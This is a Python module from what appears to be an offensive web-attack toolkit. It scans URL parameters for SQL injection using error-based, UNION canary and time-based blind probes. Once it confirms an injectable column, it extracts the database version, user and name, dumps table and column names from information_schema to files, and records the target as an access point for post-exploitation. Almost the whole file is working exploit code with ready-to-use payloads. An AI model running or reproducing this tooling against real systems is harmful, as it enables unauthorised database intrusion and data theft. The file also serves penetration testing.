"""
19. web_sqli_extract — SQL injection with verified detection & structured findings.

Detection philosophy
────────────────────
• Error-based : probe triggers a DBMS-specific error string in response body.
  Keyword list uses only patterns that appear in real DBMS error messages,
  never generic words like "admin" or "SELECT".
  Control test: same param with innocuous value must NOT contain the keyword.

• UNION-based  : inject a unique canary token (WXPLOIT_<random>) as one column
  value and confirm it appears verbatim in the response body.
  Fallback: response must differ from baseline by >5% in size.

• Time-based   : establish avg baseline over 3 requests, then send sleep probe
  twice.  Both runs must exceed baseline + 0.8×delay to avoid FP from latency.

Finding classification
──────────────────────
  VERIFIED     — canary confirmed OR double timing confirmed
  DETECTED     — keyword/size diff seen but no secondary confirmation
  UNVERIFIED   — inconclusive
"""
from __future__ import annotations

import hashlib
import random
import re
import string
import time
from typing import Optional
from urllib.parse import urlencode

from Design.colors_cli import console, escape
from modules.attack_config import AttackConfig
from modules.attacks.web_exploits import _req, _param_url
from modules.attacks.progress import found, fail, warn, section, explain, req_log
from modules.downloads import save_text
from modules.finding import (
    FindingResult, EvidenceBundle, EvidenceItem,
    VerificationStatus, ConfidenceLevel, Severity, make_finding,
)

# ─────────────────────────── constants ───────────────────────────────────────

DEFAULT_PARAMS = [
    "id", "q", "search", "page", "cat", "item", "product", "user",
    "name", "key", "s", "query", "pid", "num", "ref", "type",
]

# DBMS-specific error signatures — none of these appear on normal pages.
_DBMS_ERRORS: list[tuple[str, str]] = [
    # pattern,                               DBMS label
    (r"you have an error in your sql syntax",           "MySQL"),
    (r"warning: mysql_",                                "MySQL"),
    (r"unclosed quotation mark after the character string", "MSSQL"),
    (r"quoted string not properly terminated",          "Oracle"),
    (r"ora-\d{4,5}",                                    "Oracle"),
    (r"pg_query\(\).*failed",                           "PostgreSQL"),
    (r"sqlite_exception",                               "SQLite"),
    (r"sqlite3\.operationalerror",                      "SQLite"),
    (r"syntax error at or near",                        "PostgreSQL"),
    (r"microsoft jet database engine",                  "MSAccess"),
    (r"odbc microsoft access driver",                   "MSAccess"),
    (r"dynamic sql error",                              "Firebird"),
    (r"sqlstate\[",                                     "PDO"),
    (r"pdo.*exception",                                 "PDO"),
    (r"db2 sql error",                                  "DB2"),
    (r"invalid query.*sybase",                          "Sybase"),
    (r"com\.sybase\.jdbc",                              "Sybase"),
    (r"java\.sql\.sqlexception",                        "Java/JDBC"),
    (r"org\.hibernate\.exception",                      "Hibernate"),
    (r"nativeerror.*syntax",                            "ODBC"),
]

# Probes that trigger syntax errors
_ERROR_PROBES = [
    "'",
    '"',
    "')",
    "\\",
    "' OR '1'='1",
    '1\' AND 1=2--',
    "' AND 1=2 UNION--",
]

# UNION column guessing (1–7 columns)
_UNION_COL_RANGE = range(1, 8)

# Time-based payloads
_TIME_PROBES = [
    ("' AND SLEEP(5)-- -",                             "MySQL",      5.0),
    ("'; WAITFOR DELAY '0:0:5'-- -",                   "MSSQL",      5.0),
    ("' AND pg_sleep(5)-- -",                          "PostgreSQL",  5.0),
    ("1 AND SLEEP(5)",                                 "MySQL",       5.0),
    ("' OR SLEEP(5)-- -",                              "MySQL",       5.0),
    ("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -",   "Oracle",      5.0),
]

# DB info extraction probes (run only after UNION column count known)
_EXTRACT_TEMPLATES = [
    # {n} = column count,  {ci} = injectable column index (0-based)
    "' UNION SELECT {cols}-- -",
]

# ─────────────────────────── helpers ─────────────────────────────────────────

def _canary() -> str:
    """Generate a unique 10-char hex canary token."""
    return "WXPLOIT" + hashlib.md5(
        (str(time.time()) + str(random.random())).encode()
    ).hexdigest()[:6].upper()


def _build_union(ncols: int, canary: str, inject_col: int = 0) -> str:
    """Build a UNION SELECT with canary at inject_col, NULLs elsewhere."""
    cols = ["NULL"] * ncols
    cols[inject_col] = f"'{canary}'"
    return f"' UNION SELECT {','.join(cols)}-- -"


def _avg_baseline(h, port, tls, url, n=3) -> tuple[float, float]:
    """Return (mean_elapsed_s, mean_size) over n innocuous baseline requests."""
    times, sizes = [], []
    for _ in range(n):
        t0 = time.time()
        r = _req(h, port, tls, url)
        times.append(time.time() - t0)
        sizes.append(r["size"] if r else 0)
        time.sleep(0.1)
    mean_t = sum(times) / len(times)
    mean_s = sum(sizes) / len(sizes)
    return mean_t, mean_s


def _snippet(body: bytes, keyword: str, ctx: int = 80) -> str:
    """Return ±ctx chars around first keyword occurrence."""
    text = body.decode("utf-8", "replace")
    idx = text.lower().find(keyword.lower())
    if idx == -1:
        return ""
    start = max(0, idx - ctx)
    end = min(len(text), idx + len(keyword) + ctx)
    return text[start:end].strip()


def _check_error_in_body(body: bytes, baseline_body: bytes) -> Optional[tuple[str, str]]:
    """
    Return (pattern, dbms) if a DBMS-specific error pattern exists in body
    but NOT in the baseline, to avoid false positives from normal pages.
    """
    text = body.decode("utf-8", "replace").lower()
    base_text = baseline_body.decode("utf-8", "replace").lower() if baseline_body else ""
    for pat, dbms in _DBMS_ERRORS:
        if re.search(pat, text) and not re.search(pat, base_text):
            return pat, dbms
    return None


# ─────────────────────────── main runner ─────────────────────────────────────

def run_web_sqli_extract(target, config: AttackConfig) -> list[FindingResult]:
    console.print(f"\n[bold primary][ SQLI DATA EXTRACTION ][/bold primary]\n")
    explain(
        "SQL injection detection (3 techniques):\n"
        "• Error-based: DBMS-specific error strings (not generic keywords)\n"
        "• UNION-based: canary token injected and confirmed in response\n"
        "• Time-based: dual-measurement with baseline avg; both runs must exceed threshold\n"
        f"Testing {len(DEFAULT_PARAMS)} params"
    )

    params = [p.strip() for p in (config.http_params or ",".join(DEFAULT_PARAMS)).split(",")]
    path   = config.http_path or "/"
    tls    = config.http_use_tls
    h, port = target.host, target.port
    all_findings: list[FindingResult] = []
    total_requests = 0

    for param in params:
        section(f"Param: {param}")
        base_url = _param_url(path, param, "1")

        # ── Baseline ──────────────────────────────────────────────────────────
        console.print(f"  [dim]Getting baseline (3 requests)…[/dim]")
        base_avg_t, base_avg_size = _avg_baseline(h, port, tls, base_url)
        total_requests += 3
        base_resp = _req(h, port, tls, base_url)
        baseline_body = base_resp["body"] if base_resp else b""
        console.print(
            f"  [dim]Baseline: size≈{base_avg_size:.0f}b  latency≈{base_avg_t*1000:.0f}ms[/dim]"
        )

        # ═══════════════════════════════════════════════════════════════════════
        # Phase 1 — Error-based
        # ═══════════════════════════════════════════════════════════════════════
        console.print(f"  [dim]Phase 1 — Error-based ({len(_ERROR_PROBES)} probes)…[/dim]")
        for probe in _ERROR_PROBES:
            console.print(f"  [dim]  → {escape(probe[:40])}[/dim]", end="\r")
            resp = _req(h, port, tls, _param_url(path, param, probe))
            total_requests += 1
            if not resp:
                continue
            hit = _check_error_in_body(resp["body"], baseline_body)
            if hit:
                pat, dbms = hit
                snip = _snippet(resp["body"], pat)
                console.print()
                f = make_finding(
                    vuln_name=f"SQL Injection (Error-based, {dbms})",
                    endpoint=f"http{'s' if tls else ''}://{h}:{port}{path}",
                    parameter=param,
                    technique="error_based",
                    severity=Severity.HIGH,
                    remediation="Use parameterised queries / prepared statements. Never concatenate user input into SQL.",
                )
                f.verification_status = VerificationStatus.DETECTED
                f.set_confidence(0.75)
                f.add_evidence(
                    technique="error_based",
                    description=f"DBMS error signature matched: {dbms} pattern /{pat}/",
                    payload=probe,
                    response_snippet=snip[:200],
                    response_status=resp["status"],
                    response_size=resp["size"],
                    elapsed_ms=0.0,
                )
                f.request_count = total_requests

                # Control test: benign value must NOT trigger the same pattern
                ctrl = _req(h, port, tls, _param_url(path, param, "999"))
                total_requests += 1
                if ctrl and not _check_error_in_body(ctrl["body"], b""):
                    f.verification_status = VerificationStatus.VERIFIED
                    f.set_confidence(0.90)
                    warn(f"[VERIFIED] Error-based SQLi on '{param}' ({dbms})")
                else:
                    warn(f"[DETECTED] Error-based SQLi on '{param}' ({dbms}) — control ambiguous")

                all_findings.append(f)
                save_text(
                    f"param={param}\nprobe={probe}\ndbms={dbms}\npattern={pat}\nsnippet={snip[:300]}\n",
                    f"sqli_error_{param}.txt", host=h, subdir="sqli"
                )
                break  # one confirmed error finding per param is sufficient
        console.print()

        # ═══════════════════════════════════════════════════════════════════════
        # Phase 2 — UNION-based (canary confirmation)
        # ═══════════════════════════════════════════════════════════════════════
        console.print(f"  [dim]Phase 2 — UNION column detection (1-7 cols)…[/dim]")
        verified_cols: Optional[int] = None
        confirmed_canary: Optional[str] = None

        for ncols in _UNION_COL_RANGE:
            canary = _canary()
            probe = _build_union(ncols, canary, inject_col=0)
            console.print(f"  [dim]  → {ncols} col(s), canary={canary}[/dim]", end="\r")
            resp = _req(h, port, tls, _param_url(path, param, probe))
            total_requests += 1
            if not resp:
                continue
            body_text = resp["body"].decode("utf-8", "replace")
            if canary in body_text:
                console.print()
                verified_cols = ncols
                confirmed_canary = canary
                found(f"UNION ({ncols} col) VERIFIED — canary '{canary}' found in response", "")
                break
            # Fallback: try other inject_col positions
            for ci in range(1, ncols):
                canary2 = _canary()
                probe2 = _build_union(ncols, canary2, inject_col=ci)
                resp2 = _req(h, port, tls, _param_url(path, param, probe2))
                total_requests += 1
                if resp2 and canary2 in resp2["body"].decode("utf-8", "replace"):
                    console.print()
                    verified_cols = ncols
                    confirmed_canary = canary2
                    found(f"UNION ({ncols} col, ci={ci}) VERIFIED — canary '{canary2}'", "")
                    break
            if verified_cols:
                break
        if not verified_cols:
            console.print()

        if verified_cols:
            f_union = make_finding(
                vuln_name=f"SQL Injection (UNION-based, {verified_cols} cols)",
                endpoint=f"http{'s' if tls else ''}://{h}:{port}{path}",
                parameter=param,
                technique="union_canary",
                severity=Severity.CRITICAL,
                remediation="Use parameterised queries. Disable verbose DB error output.",
            )
            f_union.verification_status = VerificationStatus.VERIFIED
            f_union.set_confidence(0.95)
            f_union.add_evidence(
                technique="union_canary",
                description=f"Canary token '{confirmed_canary}' reflected verbatim in response",
                payload=_build_union(verified_cols, confirmed_canary or "?"),
                response_snippet=confirmed_canary or "",
                response_status=200,
                response_size=0,
                elapsed_ms=0.0,
            )
            f_union.request_count = total_requests
            all_findings.append(f_union)

            # Phase 2b — DB info extraction
            console.print(f"  [dim]Phase 2b — Extracting DB metadata…[/dim]")
            extract_canary = _canary()
            if verified_cols >= 3:
                cols_expr = ["NULL"] * verified_cols
                cols_expr[0] = "version()"
                cols_expr[1] = "user()"
                cols_expr[2] = "database()"
                probe_ex = f"' UNION SELECT {','.join(cols_expr)}-- -"
            elif verified_cols == 2:
                probe_ex = "' UNION SELECT version(),user()-- -"
            else:
                probe_ex = "' UNION SELECT version()-- -"

            resp_ex = _req(h, port, tls, _param_url(path, param, probe_ex))
            total_requests += 1
            if resp_ex:
                body_ex = resp_ex["body"].decode("utf-8", "replace")
                # MySQL version looks like: 8.0.32-MariaDB or 5.7.42
                ver_match = re.search(r"\b(\d+\.\d+[\.\d\w\-]+)\b", body_ex)
                if ver_match:
                    ver = ver_match.group(1)
                    found("DB version extracted!", f"version={ver}")
                    save_text(
                        f"param={param}\nversion={ver}\nprobe={probe_ex}\n",
                        f"sqli_extract_{param}.txt", host=h, subdir="sqli"
                    )

            # Phase 2c — table / column dump
            console.print(f"  [dim]Phase 2c — Schema enumeration…[/dim]")
            if verified_cols >= 3:
                table_probe = (
                    f"' UNION SELECT table_name,table_schema,NULL"
                    f"{',NULL' * (verified_cols - 3)}"
                    f" FROM information_schema.tables WHERE table_schema=database()-- -"
                )
                col_probe = (
                    f"' UNION SELECT column_name,table_name,NULL"
                    f"{',NULL' * (verified_cols - 3)}"
                    f" FROM information_schema.columns WHERE table_schema=database()-- -"
                )
            else:
                table_probe = "' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=database()-- -"
                col_probe = "' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_schema=database()-- -"

            for label, dump_probe in [("tables", table_probe), ("columns", col_probe)]:
                req_log("GET", f"…?{param}= [{label} dump]")
                resp_d = _req(h, port, tls, _param_url(path, param, dump_probe))
                total_requests += 1
                if not resp_d or resp_d["size"] == 0:
                    continue
                body_d = resp_d["body"].decode("utf-8", "replace") if isinstance(resp_d["body"], bytes) else str(resp_d["body"])
                # Only save if response differs meaningfully from baseline
                size_diff = abs(resp_d["size"] - base_avg_size) / max(base_avg_size, 1)
                if size_diff > 0.05:
                    content = (
                        f"=== SQLI {label.upper()} DUMP ===\n"
                        f"Target: {h}:{port}\n"
                        f"Parameter: {param}\n"
                        f"Probe: {dump_probe}\n"
                        f"Timestamp: {time.strftime('%Y-%m-%d %H:%M:%S')}\n"
                        f"Response Size: {resp_d['size']} bytes (baseline≈{base_avg_size:.0f})\n"
                        f"{'─'*40}\n\n"
                        f"{body_d[:200000]}\n"
                    )
                    save_text(content, f"sqli_dump_{param}_{label}.txt", host=h, subdir="sqli")
                    console.print(f"  [muted]{label} dump saved ({resp_d['size']}b, Δ{size_diff:.0%} vs baseline)[/muted]")
                else:
                    console.print(f"  [dim]{label}: response identical to baseline — not saved[/dim]")

        # ═══════════════════════════════════════════════════════════════════════
        # Phase 3 — Time-based blind (dual measurement)
        # ═══════════════════════════════════════════════════════════════════════
        console.print(f"  [dim]Phase 3 — Time-based blind ({len(_TIME_PROBES)} probes)…[/dim]")
        for probe, dbtype, delay in _TIME_PROBES:
            console.print(f"  [dim]  → {dbtype} SLEEP({delay:.0f}s)…[/dim]", end="\r")

            # First measurement
            t0 = time.time()
            r1 = _req(h, port, tls, _param_url(path, param, probe))
            e1 = time.time() - t0
            total_requests += 1

            if e1 < base_avg_t + delay * 0.8:
                continue  # fast → no delay triggered

            # Second measurement to confirm (not just network jitter)
            time.sleep(0.5)
            t0 = time.time()
            r2 = _req(h, port, tls, _param_url(path, param, probe))
            e2 = time.time() - t0
            total_requests += 1

            if e2 >= base_avg_t + delay * 0.8:
                console.print()
                f_t = make_finding(
                    vuln_name=f"SQL Injection (Time-based blind, {dbtype})",
                    endpoint=f"http{'s' if tls else ''}://{h}:{port}{path}",
                    parameter=param,
                    technique="time_based",
                    severity=Severity.HIGH,
                    remediation="Use parameterised queries. Restrict DB user privileges.",
                )
                f_t.verification_status = VerificationStatus.VERIFIED
                f_t.set_confidence(0.85)
                f_t.add_evidence(
                    technique="time_based",
                    description=(
                        f"{dbtype} sleep probe: run1={e1:.2f}s, run2={e2:.2f}s, "
                        f"baseline_avg={base_avg_t:.2f}s, threshold={base_avg_t + delay*0.8:.2f}s"
                    ),
                    payload=probe,
                    response_snippet="",
                    elapsed_ms=(e1 + e2) / 2 * 1000,
                )
                f_t.request_count = total_requests
                warn(f"[VERIFIED] Time-based blind SQLi ({dbtype}) on '{param}' — {e1:.1f}s / {e2:.1f}s")
                save_text(
                    f"param={param}\ntype={dbtype}\nrun1={e1:.2f}s\nrun2={e2:.2f}s\n"
                    f"baseline={base_avg_t:.2f}s\nprobe={probe}\n",
                    f"sqli_blind_{param}_{dbtype}.txt", host=h, subdir="sqli"
                )
                all_findings.append(f_t)
                break  # one confirmed time-based per param
        console.print()

    # ─── Summary ─────────────────────────────────────────────────────────────
    actionable = [f for f in all_findings if f.is_actionable()]
    if not actionable:
        fail("No SQL injection confirmed",
             f"tested {len(params)} params × {len(_ERROR_PROBES) + len(_UNION_COL_RANGE) * 2 + len(_TIME_PROBES)} probes each")
    else:
        console.print(f"\n  [bold success]✓ SQLi findings: {len(actionable)} confirmed[/bold success]")
        for f in actionable:
            console.print(f"  [success]  {f}[/success]")
        try:
            from modules.attacks.post_exploit import save_access_point
            primary_f = actionable[0]
            save_access_point(
                target,
                method="sqli",
                evidence={
                    "parameter": primary_f.parameter,
                    "endpoint": primary_f.endpoint,
                    "technique": primary_f.technique,
                },
            )
        except Exception:
            pass

    # ─── Report ──────────────────────────────────────────────────────────────
    try:
        from modules.reporter import save_attack_report
        save_attack_report(
            host=target.host,
            attack_name="sqli_extract",
            target_info=f"HTTP{' S' if config.http_use_tls else ''}  {target.host}:{target.port}{path}",
            findings=[str(f) for f in actionable],
            requests_made=total_requests,
        )
    except Exception:
        pass

    return all_findings


# ─── Dispatch shim (called by main.DISPATCH) ─────────────────────────────────
def run(target, config: AttackConfig):
    return run_web_sqli_extract(target, config)
